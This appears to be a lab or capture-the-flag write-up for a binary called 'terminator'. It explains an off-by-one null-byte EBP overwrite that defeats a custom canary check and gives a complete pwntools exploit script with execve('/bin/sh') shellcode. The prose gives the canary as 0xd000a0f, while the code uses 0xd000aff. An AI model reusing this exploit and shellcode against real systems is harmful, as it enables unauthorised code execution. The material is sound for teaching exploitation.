## Description
So in this case, `main` calls `start`, which calls `read_buf`. 

`read_buf` simply reads an 80 byte stack buffer using `read(STDIN, &buf, 0x50)`, then it null terminates it using the return value of the syscall. So this allows us to overwrite the least significant byte of EBP with a null byte. I didn't see how this could be useful at first, because the now clobbered EBP does not point into our buffer. However, I realized that we can actually control the argv[1] value to move our stack higher, so that we can actually make use of this ebp overwrite. Once we get the new EBP to point into the buffer, we can then set up the buffer to contain a fake canary value `0xd000a0f`, so when start is ready to complete its exit sequence: 

```c
   0x080493f2 <+61>:    leave                                            /* mov esp, ebp; pop ebp */
   0x080493f3 <+62>:    push   eax
   0x080493f4 <+63>:    mov    eax,DWORD PTR [esp+0x4]  
   0x080493f8 <+67>:    cmp    eax,0xd000aff                     /* canary check*/
   0x080493fd <+72>:    jne    0x8049404 <stack_error>
   0x080493ff <+74>:    pop    eax
   0x08049400 <+75>:    add    esp,0x4
   0x08049403 <+78>:    ret
```
So the `leave` instruction will move our stack to our buffer, where we can have a bunch of fake canaries followed by our return address. This way, the canary check will pass when it uses the esp relative offset. I suppose the problem with this style of canary check is that it doesn't protect EBP/ESP from being altered by an overflow.  
## Exploit

```
#!/usr/bin/env python3
from pwn import * 
import sys
context.update(arch='i386', os='linux')
TARGET = '/home/lab04/terminator/target'
#utils from libc
canary = p32(0x0d000aff)
#payload crafting here
payload = p32(0xdeadbeef)
payload += canary
payload += canary
payload += p32(0xffffdfaa) # pointer to shellcode start
payload += canary
payload += p32(0xaabbccdd)
payload += b"A"*(80-len(payload))
payload = bytearray(payload)
payload = bytes(payload)


pad = b'\x90'*4*24 # this padding causes the buffer to overlap with the altered ebp value
shellcode = asm('''
/* execve(path='/bin///sh', argv=['sh'], envp=0) */
/* push '/bin///sh\x00' */
push 0x68
push 0x732f2f2f
push 0x6e69622f
mov ebx, esp
/* push argument array ['sh\x00'] */
/* push 'sh\x00\x00' */
push 0x1010101
xor dword ptr [esp], 0x1016972
xor ecx, ecx
push ecx /* null terminate */
push 4
pop ecx
add ecx, esp
push ecx /* 'sh\x00' */
mov ecx, esp
xor edx, edx
/* call execve() */
push 0x4b /* 0xb */
pop eax
xor eax, 0x40
int 0x80
''') 
arguments = [pad + shellcode]
argv = [TARGET] + arguments

# gdb script
gdbscript = '''
init-pwndbg
b *main
c
b *start+28
c
x/100wx $ebp
'''

if '-d' in sys.argv: 
    p = gdb.debug(argv, env={}, gdbscript=gdbscript)
else: 
    p = process(argv, env={})

# send the payload here
p.send(payload)
p.interactive()
```
